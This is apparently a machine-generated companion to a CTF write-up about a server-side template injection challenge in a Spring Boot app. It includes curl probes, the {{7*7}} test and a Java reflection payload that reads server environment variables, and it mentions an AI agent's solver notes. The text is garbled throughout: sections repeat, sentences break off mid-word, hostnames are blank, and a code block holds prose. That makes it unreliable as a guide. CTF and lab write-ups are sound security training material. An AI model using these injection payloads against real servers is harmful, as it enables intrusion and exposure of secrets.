# Rendered message

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-95A03DE9E422DAA6`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-23/web-day-11-template-temper.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-23/web-day-11-template-temper.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

The prompt is identical across all three modes: 🌐 Template Temper — "The template engine is feeling expressive today — it evaluates everything it hears. Whisper the right incantation and make the server speak in expressions." The name and prompt both point squarely at Server-Side Template Injection (SSTI): "evaluates everything it hears," "speak in expressions." What is delivered. Nothing to download. The start response carries a targets[] list; each entry is { "id": "Target N", "url": "https://.2026.huntress.ctf.games/" }. The base and Time Trial each expose one target; Mastery exposes three (one per set). The host hex is a fresh, variant-specific instance id every time. The questions. Every question is the same shape — one per target: id: proof-1 (base/TT), or proof-1, proof-2, proof-3 (Mastery, each tagged with set: 1/2/3). question text: *"Recover the proof from Target N."* answer_fo

## Concept

The prompt is identical across all three modes: 🌐 Template Temper — "The template engine is feeling expressive today — it evaluates everything it hears. Whisper the right incantation and make the server speak in expressions." The name and prompt both point squarely at Server-Side Template Injection (SSTI): "evaluates everything it hears," "speak in expressions." What is delivered. Nothing to download. The start response carries a targets[] list; each entry is { "id": "Target N", "url": "https://.2026.huntress.ctf.games/" }. The base and Time Trial each expose one target; Mastery exposes three (one per set). The host hex is a fresh, variant-specific instance id every time. The questions. Every question is the same shape — one per target: id: proof-1 (base/TT), or proof-1, proof-2, proof-3 (Mastery, each tagged with set: 1/2/3). question text: *"Recover the proof from Target N."* answer_fo

## Objective

sed -n '1,40p' scratch/d23_tmpl_general.py

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon (base variant)
- Recon (base variant) (command 2)
- Finding the injection
- Finding the injection (command 2)

## Tools

curl, python

## Phases

### recon: Recon (base variant)

The base target's landing page (GET /) is a Spring Boot "Message Mill" workspace: The cards spell out the intended path in prose: *"Inspect the visible notes, map the feature route, and verify the server trust decision,"* and *"the protected effect still requires a valid proof of concept."* Two recon endpoints matter: robots.txt on this variant is only the boilerplate "content-signals" licence text — a red herring for the SSTI variant (it becomes meaningful on other Mastery targets, see section

```bash
curl -s https://

/robots.txt
curl -s https://

/api/clues
```

**Expected:** Message Mill · Spring Boot

...

...

[Open workspace notes](/api/clues)
...
{"current_role":"analyst","framework":"Spring Boot","feature_route":"/process-fbda5a"}

### recon: Recon (base variant) (command 2)

The base target's landing page (GET /) is a Spring Boot "Message Mill" workspace: The cards spell out the intended path in prose: *"Inspect the visible notes, map the feature route, and verify the server trust decision,"* and *"the protected effect still requires a valid proof of concept."* Two recon endpoints matter: robots.txt on this variant is only the boilerplate "content-signals" licence text — a red herring for the SSTI variant (it becomes meaningful on other Mastery targets, see section

**Expected:** Message Mill · Spring Boot

...

...

[Open workspace notes](/api/clues)
...
{"current_role":"analyst","framework":"Spring Boot","feature_route":"/process-fbda5a"}

### exploitation: Finding the injection

Probing the route by field name and syntax (scratch script d23_tmpl_probe.py sweeps message/template/name/content/text/input as both form-encoded and JSON, against {{7*7}}, ${7*7}, #{7*7}, , T(java.lang.Math).PI, etc.), the engine responds only to the form field template on the feature route; other fields are ignored. The engine is Jinja-style {{ ... }}; ${} and #{} are echoed literally. By hand: The decoded markers (all variant-independent engine behaviour). These $R" \ H 'Content-Type: applica

```bash
R=/process-fbda5a # read this from /api/clues per variant
curl -s "https://

$R" \
 -H 'Content-Type: application/x-www-form-urlencoded' \
 --data-urlencode 'template={{7*7}}'
# ->
```

**Expected:** arithmetic is evaluated: SSTI confirmed

### exploitation: Finding the injection (command 2)

Probing the route by field name and syntax (scratch script d23_tmpl_probe.py sweeps message/template/name/content/text/input as both form-encoded and JSON, against {{7*7}}, ${7*7}, #{7*7}, , T(java.lang.Math).PI, etc.), the engine responds only to the form field template on the feature route; other fields are ignored. The engine is Jinja-style {{ ... }}; ${} and #{} are echoed literally. By hand: The decoded markers (all variant-independent engine behaviour). These $R" \ H 'Content-Type: applica

```python
` outputs
survive only in `notes-agent1.md`: the attempt folder saved no raw POST response body
(Layer 1 logged only its GET probes, in `web_l1/proof_hunt-proof-1.json`), so these are
the agent's recorded observation, not a captured byte on disk:

| payload | `
` output | meaning |
| --- | --- | --- |
| `{{7*7}}` | `49` | expressions are evaluated |
| `{{''.getClass().getName()}}` | `java.lang.String` | Java object graph reachable (confirms the Spring/Java engine) |
| `{{objective}}` | **the proof** | the app exposes the proof as a template variable named `objective` |

### Getting the proof

The decisive discovery is that the challenge author exposes the proof directly as a
template variable `objective`. The minimal, surgical payload is therefore just:
```

**Expected:** arithmetic is evaluated: SSTI confirmed

### exploitation: Finding the injection (command 3)

Probing the route by field name and syntax (scratch script d23_tmpl_probe.py sweeps message/template/name/content/text/input as both form-encoded and JSON, against {{7*7}}, ${7*7}, #{7*7}, , T(java.lang.Math).PI, etc.), the engine responds only to the form field template on the feature route; other fields are ignored. The engine is Jinja-style {{ ... }}; ${} and #{} are echoed literally. By hand: The decoded markers (all variant-independent engine behaviour). These $R" \ H 'Content-Type: applica

Documented artifact:
That returns the `proof_` value (variant-specific; not reproduced here), which
is submitted verbatim under `proof-1`.

A heavier gadget was available but unnecessary — `notes-agent1.md` records that the
environment was readable with
`{{ ''.getClass().forName('java.lang.System').getenv() }}` — but reading `{{objective}}`
is one request and avoids pulling unrelated secrets, which the rules forbid using anyway.
(That is the only reflection/RCE gadget the notes record for this variant; no `{% set %}`
or other gadget is attested on disk.)

---

## 3. How the solver does it

There are two pieces of code in play: the shipped Layer 1 reader, and the agent's
one-off solver. **The shipped reader could not solve this challenge**; the agent's
script did.

### The shipped Layer 1 reader — and why it missed

`solvers/web/proof_hunt.py` (loaded by name by `tools/web_open.py` as
`solve_targets(targets, ctx)`) is the armed, variant-proof reader for the web track. It
knows an SSTI

**Expected:** arithmetic is evaluated: SSTI confirmed

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-23/web-day-11-template-temper.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-23/web-day-11-template-temper.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
